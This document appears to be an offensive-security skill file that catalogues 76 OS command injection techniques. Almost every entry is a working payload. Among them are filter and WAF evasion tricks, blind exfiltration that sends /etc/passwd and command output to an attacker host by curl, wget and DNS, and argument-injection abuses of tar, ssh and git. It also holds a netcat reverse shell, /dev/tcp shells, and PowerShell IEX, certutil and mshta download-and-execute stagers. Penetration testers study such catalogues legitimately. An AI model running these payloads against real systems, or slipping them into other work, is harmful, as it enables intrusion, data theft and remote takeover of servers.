# Command Injection Technique Catalog (60+)

The core of this skill. Each entry (`▸`) is a distinct technique with a concrete
payload and when to use it. Grouped §A–§I. Foundation is
[PortSwigger](https://portswigger.net/web-security/os-command-injection); advanced
entries draw on [HackTricks](https://book.hacktricks.wiki/en/linux-hardening/bypass-bash-restrictions/index.html),
[PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection),
[GTFOBins](https://gtfobins.github.io/), and real CVE/bounty writeups. Prove with
`id`/`sleep`/an OAST ping to **your own** host; keep reverse shells lab-only.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 10 · §B 9 · §C 8 · §D 8 · §E 12 · §F 6 · §G 8 · §H 8 · §I 7 =
> **76** distinct techniques. Pick by shell/context (`04`) and channel (`01`).

---

## §A — Detection & confirmation primitives

**▸ A1. One-metacharacter probe ★.** Send each separator alone to learn the parser
before weaponizing (also minimises WAF noise).
```
‹orig›;      ‹orig›|      ‹orig›&      ‹orig›&&      ‹orig›`      ‹orig›$(
```

**▸ A2. Non-fakeable arithmetic proof.** Prove *execution* (not reflection) with a
computed value you never sent.
```
‹orig›; expr 131071 \* 65537      → 8589803519
‹orig`echo $((7*7))`              → 49 appears
```

**▸ A3. Time delay (`sleep`) ★.** The universal blind confirm; compare to a 0s baseline.
```
‹orig›; sleep 10          vs   ‹orig›; sleep 0
```

**▸ A4. Loopback `ping` delay.** When `sleep` is missing/filtered; packet count = seconds.
```
‹orig› & ping -c 10 127.0.0.1 &        (Unix)
‹orig› & ping -n 10 127.0.0.1 &        (Windows, -n)
```

**▸ A5. OOB DNS confirm ★.** Force a lookup to your collaborator; a hit = execution.
```
‹orig›; nslookup ‹ID›.oast.site        (also: host / dig / drill)
```

**▸ A6. OOB HTTP confirm.** When DNS is logged-only or you want a request body.
```
‹orig›; curl http://‹ID›.oast.site/    ‹orig›; wget -qO- http://‹ID›.oast.site/
```

**▸ A7. Output-redirection oracle.** Blind-but-reachable webroot → write then fetch.
```
‹orig› & whoami > /var/www/static/o.txt &      → GET /o.txt
```

**▸ A8. Boolean/error oracle.** Toggle a visible difference (status/length/string).
```
‹orig›; test -r /etc/shadow && echo AAA || echo BBB
‹orig›; [ $(id -u) -eq 0 ] && sleep 5
```

**▸ A9. Leading-dash argument probe.** Distinguish argument injection from metachar.
```
‹orig›=--version       ‹orig›=--help       filename: -x.jpg
```

**▸ A10. Second-order OAST canary.** Plant a unique callback in each stored field;
a delayed hit reveals a background-job sink.
```
‹storedfield›=x; nslookup ‹fieldname›.‹ID›.oast.site
```

---

## §B — Separators & command chaining

**▸ B1. Semicolon `;` (Unix) ★.** Unconditional sequential run.
```
127.0.0.1; id
```

**▸ B2. Pipe `|`.** Feeds output onward; often fires even when `;` is stripped; the
injected command's output replaces the original's.
```
127.0.0.1| id        127.0.0.1|whoami
```

**▸ B3. Logical AND `&&`.** Runs second only if first succeeds (keep a valid first arg).
```
127.0.0.1 && id
```

**▸ B4. Logical OR `||`.** Runs second only if first *fails* — give a bad first arg.
```
" || id                invalidhost||id
```

**▸ B5. Background `&`.** Detaches first command; both run. Works on Unix **and**
Windows; good when output is swallowed.
```
127.0.0.1 & id         ‹orig› & ping -c10 127.0.0.1 &
```

**▸ B6. Newline separator `%0a`/`%0d` ★.** A raw LF/CR acts like `;` on Unix shells;
sails past filters that only block `;|&`.
```
127.0.0.1%0aid         127.0.0.1%0Aid         (CRLF) %0d%0a
```

**▸ B7. Backtick substitution `` `…` `` (Unix).** Inline execution — fits inside a
larger argument.
```
‹orig›`id`             nslookup `whoami`.‹ID›.oast.site
```

**▸ B8. `$( … )` substitution (Unix) ★.** Modern inline exec; nests cleanly, no quote
issues with backticks.
```
‹orig›$(id)            ‹orig›$(curl http://‹ID›.oast.site)
```

**▸ B9. Nested / chained substitution.** Build sub-parts when characters are scarce.
```
who$(echo am)i         $(printf $(echo aWQ=|base64 -d))
```

---

## §C — Within-context / quote breakout

When your input lands *inside* quotes or an existing command string.

**▸ C1. Double-quote breakout.** `cmd "…‹here›…"` → close, inject, re-open/comment.
```
"; id; "             "; id #             " && id && "
```

**▸ C2. Single-quote breakout.** `cmd '…‹here›…'`.
```
'; id; '             '; id #             ' || id '
```

**▸ C3. Break out of a backtick/`$()` the app added.** Your input sits inside the
app's own substitution.
```
`; id`  →  close with extra backtick:  x`id`      $( ... ):  x);id;#
```

**▸ C4. Comment out the trailing text `#`.** Discard the rest of the original command
so your payload is the tail.
```
127.0.0.1; id #                  (everything after # ignored)
```

**▸ C5. Drop remaining args with a separator.** When you can't comment, background/
terminate so trailing fixed args don't break syntax.
```
127.0.0.1; id ;                  127.0.0.1 & id &
```

**▸ C6. Argument-position space breakout.** Input is a bare arg (unquoted); a space
starts a new token / option.
```
127.0.0.1 -v        file.txt -o /tmp/x        (→ argument injection, §H/07)
```

**▸ C7. Variable-expansion breakout `${…}`.** Input inside a `"${var}"`-style context;
close the brace and inject.
```
};id;{           "}; id; #
```

**▸ C8. Newline inside quotes.** Many shells end the statement at LF even within a
weakly-quoted context in the surrounding script.
```
127.0.0.1%0aid%0a
```

---

## §D — Spaceless / whitespace-restricted

When spaces are stripped or blocked (very common filter). See `05` for depth.

**▸ D1. `${IFS}` for spaces ★.** Internal Field Separator expands to whitespace.
```
cat${IFS}/etc/passwd        ls${IFS}-la
```

**▸ D2. `$IFS$9` / `${IFS%??}`.** `$9` (empty positional) terminates `$IFS` cleanly;
works where bare `$IFS` won't separate.
```
cat$IFS$9/etc/passwd        X=$IFS;cat${X}/etc/passwd
```

**▸ D3. Brace expansion (comma = arg split) ★.** No spaces needed at all.
```
{cat,/etc/passwd}           {ls,-la}            {ping,-c,1,127.0.0.1}
```

**▸ D4. Input redirection `<`.** Feed a file without a space before the path.
```
cat</etc/passwd             sh</dev/tcp/‹LHOST›/‹LPORT›    (bash)
```

**▸ D5. Tab instead of space `%09`.** Tab is a field separator too.
```
cat%09/etc/passwd           ;ls%09-la%09/home
```

**▸ D6. Newline as both separator and layout.** `%0a` ends the command; combine with
redirection for spaceless args.
```
127.0.0.1%0acat</etc/passwd
```

**▸ D7. Here-string `<<<`.** Pass data to stdin with no file and few spaces.
```
rev<<<dwssap/cte/<            tr A-Z a-z<<<HELLO
```

**▸ D8. `{,…}` leading-comma glue.** Build argv with empty first element — PaTT idiom.
```
{,/???/?s?/?a?,/etc/passwd}  cat{,/etc/passwd}
```

---

## §E — Character & string construction (dodge keyword/char blacklists)

**▸ E1. Quote insertion splits keywords ★.** Empty quotes vanish at exec; break a
banned word.
```
w'h'o'am'i      wh""oami      "wh"o'am'i      c""at /etc/passwd
```

**▸ E2. Backslash insertion.** `\` before a normal char is dropped by the shell.
```
w\h\o\am\i      /\b\i\n/////s\h      c\a\t /etc/passwd
```

**▸ E3. `$@` / `$0` / `${x}` inert insertion.** Expands to nothing between letters.
```
who$@ami        who${x}ami        echo whoami|$0
```

**▸ E4. Variable assembly.** Build the command from pieces assigned inline.
```
a=c;b=at;$a$b /etc/passwd        IFS=,;`cat<<<uname,-a`
```

**▸ E5. `base64 | base64 -d | sh` ★.** Carry the whole payload as base64 so no raw
keyword/char appears.
```
echo aWQ=|base64 -d|sh              bash -c "$(base64 -d<<<aWQK)"
echo 'id'|base64  → aWQK            # encode your command first
```

**▸ E6. ANSI-C `$'\x..'` hex quoting.** Reconstruct bytes the filter would block.
```
$'\x69\x64'                         # id
abc=$'\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64';cat $abc
```

**▸ E7. `printf`/`xxd`/`echo -e` byte reconstruction.** Alternate decoders.
```
$(printf '\x69\x64')                echo -e "\x69\x64"|sh
xxd -r -p<<<6964|sh                 # "id"
```

**▸ E8. `tr` character shift.** Build forbidden chars by shifting others.
```
cat $(echo . | tr '!-0' '"-1')etc$(echo . | tr '!-0' '"-1')passwd
```

**▸ E9. `rev` reversed command.** Hide the keyword reversed; un-reverse at runtime.
```
$(rev<<<'imaohw')                   # whoami
echo dwssap/cte/|rev                # → /etc/passwd
```

**▸ E10. Substring of an env var for scarce chars ★.** Get `/` without typing it.
```
cat ${HOME:0:1}etc${HOME:0:1}passwd     # ${HOME:0:1} == "/"
X=${PATH:0:1};cat ${X}etc${X}passwd     # ${PATH:0:1} == "/"
```

**▸ E11. Wildcard / glob path construction ★.** Match binaries/paths without naming
them — dodges path blacklists.
```
/???/??t /???/p??s??                # /bin/cat /etc/passwd
/e??/p?????                         # /etc/passwd
/???/?s? -?a                        # /bin/ncat-ish etc.
```

**▸ E12. Keyword comment/concat splitting.** Interpolate so the literal keyword never
appears contiguously.
```
ca\t /etc/passwd        who"$x"ami        n''c -e /bin/sh ‹LHOST› ‹LPORT›
```

---

## §F — Encoding, transport & delivery

**▸ F1. URL-encode metacharacters.** Survive URL parsing / basic string filters.
```
%3B=;  %7C=|  %26=&  %0a=LF  %60=`  %24%28=$(   →  127.0.0.1%3Bid
```

**▸ F2. Double URL-encoding.** When a proxy/WAF decodes once but the app decodes twice.
```
%253B → %3B → ;            127.0.0.1%253Bid
```

**▸ F3. Unicode / full-width homoglyph quotes (WorstFit).** Full-width `＂`/`｜` get
normalised to ASCII by some runtimes *after* the filter.
```
＂ --use-askpass=calc ＂       (best-fit mapping → " on Windows)
```
[WorstFit / best-fit mapping abuse](https://blog.orange.tw/posts/2025-01-worstfit-unveiling-hidden-transformers-of-windows-ansi/).

**▸ F4. Parameter pollution / split across inputs.** Split the payload across
duplicate params or multipart parts the app concatenates but the WAF sees in pieces.
```
?cmd=127.0.0.1;&cmd=id          (framework joins duplicates)
```

**▸ F5. Method/channel swap.** Reflection or filtering differs by GET/POST/JSON/XML —
move the param to the body (or JSON) to dodge a query-string WAF rule.

**▸ F6. Header/log-reaching newline injection.** Inject via `User-Agent`, `Referer`,
`X-Forwarded-For`, filename — values that flow into a shelled log/analytics/cron job
(second-order). CRLF + command.
```
User-Agent: ()\{ :;};/bin/bash -c 'id'       (Shellshock, CVE-2014-6271)
```

---

## §G — Blind extraction & OOB (catalog; full detail in `06`)

**▸ G1. Conditional time exfil ★.** Delay iff a guessed byte is correct → read char by char.
```
‹orig›; if [ "$(whoami|cut -c1)" = r ]; then sleep 10; fi
```

**▸ G2. DNS subdomain exfil ★.** Put command output in the DNS label to your collaborator.
```
‹orig›; nslookup `whoami`.‹ID›.oast.site
‹orig›; load=$(id|tr ' ' '-');curl $load.‹ID›.oast.site
```

**▸ G3. DNS-safe base64/hex exfil.** Survive charset/length limits of DNS labels.
```
‹orig›; curl $(id|base64|tr -d '='|tr '[:upper:]' '[:lower:]').‹ID›.oast.site
```

**▸ G4. HTTP body exfil.** Send a whole file/output in a POST to your host.
```
‹orig›; curl -X POST --data-binary @/etc/passwd http://‹YOUR-HOST›/x
‹orig›; wget --post-file=/etc/passwd http://‹YOUR-HOST›/x
```

**▸ G5. Webroot redirection read.** `cmd > webroot/file` then GET (`A7`).
```
‹orig› & id > /var/www/html/.x.txt &
```

**▸ G6. Chunked DNS exfil.** Long output → iterate `cut -c` offsets, one lookup per
≤63-char label, reassemble server-side.
```
‹orig›; for i in 1 2 3; do nslookup $(sed -n ${i}p /etc/passwd|base64).‹ID›.oast.site; done
```

**▸ G7. Boolean char-walk (time).** Binary-search each byte with `>` comparisons and a
delay oracle (7 requests/char).
```
‹orig›; [ $(printf %d \'$(id|cut -c1)) -gt 64 ] && sleep 5
```

**▸ G8. Blind file-read via per-byte sleep.** Same as G1/G7 but target a file's bytes
(`head -c`, `dd`) when no stdout channel exists at all.
```
‹orig›; [ "$(cut -c‹n› /etc/passwd)" = "‹guess›" ] && sleep 5
```

---

## §H — Argument / option injection (catalog; full detail in `07`)

For `execve`/array-exec sinks where metacharacters are inert but you control an arg.

**▸ H1. `tar --checkpoint-action=exec= ★`.** Checkpoint hook runs a command.
```
tar cf x.tar --checkpoint=1 --checkpoint-action=exec=sh\ shell.sh ‹file›
# as a filename:  --checkpoint=1  and  --checkpoint-action=exec=…  (wildcard, §9/02)
```

**▸ H2. `find … -exec ‹cmd› ;`.** If you control a `find` argument.
```
. -exec sh -c id \; -quit        . -execdir sh -c id \; -quit
```

**▸ H3. `curl -o` / `--config` ★.** Arbitrary file write, or read commands from a file.
```
http://x/ -o /var/www/html/shell.php       -K /path/to/attacker.conf
```

**▸ H4. `wget --post-file` / `--use-askpass` / `-O`.** Exfil a local file, or run a
command as the "askpass" helper, or overwrite a file.
```
--post-file=/etc/passwd http://‹YOUR-HOST›/      --use-askpass=/tmp/cmd http://0/
-O /etc/cron.d/x http://‹YOUR-HOST›/job
```

**▸ H5. `ssh -oProxyCommand=` ★.** Hyphen-prefixed host → ssh option → command exec
(root of docker CVE-2019-13139).
```
-oProxyCommand=;id;              ssh '-oProxyCommand=touch /tmp/pwn' x@x
```

**▸ H6. `git` option/handler abuse ★.** `ext::`, `--upload-pack`, `-c core.*`.
```
git clone 'ext::sh -c id'                    git clone --upload-pack='id #' repo
git ls-remote --upload-pack='id >&2 #' x     git -c core.sshCommand='id' clone …
```

**▸ H7. `zip --unzip-command` / `7z`.** Archive helpers that shell out.
```
zip x.zip ‹file› -T --unzip-command='sh -c id'
7z a x -ttar an attacker-named @listfile / -o tricks
```

**▸ H8. `rsync -e`, `tcpdump -z`, `mysql`, and the `--` stopper.** Remote-shell /
rotate-hook options; `--` ends option parsing (the mitigation to test for).
```
rsync -e 'sh -c id' x::              tcpdump -w /tmp/x -z /tmp/rotate.sh -G1 -W1
# fix/bypass test:   program -- ‹userinput›   (does the app insert --? if not, vuln)
```

---

## §I — Windows cmd.exe & PowerShell specifics

**▸ I1. cmd separators `& | && ||`.** `;` is **not** a cmd separator; use these.
```
127.0.0.1 & whoami        127.0.0.1 | whoami        x||whoami
```

**▸ I2. cmd variable-substring obfuscation.** Build words from env-var slices (no
banned literal).
```
ping %PROGRAMFILES:~10,-5%           %CommonProgramFiles:~10,-18%
```

**▸ I3. cmd caret `^` escaping.** `^` is a no-op escape that breaks keyword matches.
```
who^ami        p^i^n^g 127.0.0.1        c^alc
```

**▸ I4. PowerShell separators `;` `|`.** Chain inside a PowerShell sink.
```
127.0.0.1; whoami        127.0.0.1 | Out-String; whoami
```

**▸ I5. PowerShell download-exec (`IEX`) ★.** Fileless stager.
```
powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://‹YOUR-HOST›/a.ps1')"
```

**▸ I6. PowerShell `-EncodedCommand` (base64).** Bypass quoting/char filters.
```
powershell -enc ‹base64-UTF16LE›          # [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('…'))
```

**▸ I7. LOLBin download-exec (`certutil`/`bitsadmin`/`mshta`).** Living-off-the-land
fetch+run when PowerShell is watched.
```
certutil -urlcache -f http://‹YOUR-HOST›/a.exe a.exe & a.exe
mshta http://‹YOUR-HOST›/a.hta
```

---

## Choosing fast

- Output comes back? → §A2 proof, then read via §B. No output? → §A3/§A5 (time/OOB).
- Know the shell? → §B separators (Unix) or §I (Windows). Inside quotes? → §C.
- Spaces blocked? → §D. Keyword/char blocked? → §E, then `05`.
- WAF in the way? → §F and `05-filter-and-waf-bypass.md`.
- Need to *read* data blindly? → §G and `06-blind-and-oob.md`.
- Metachars inert but you control an arg? → §H and `07-argument-injection.md`.
- Confirmed and want a shell / full automation? → `08` and commix (`10`).
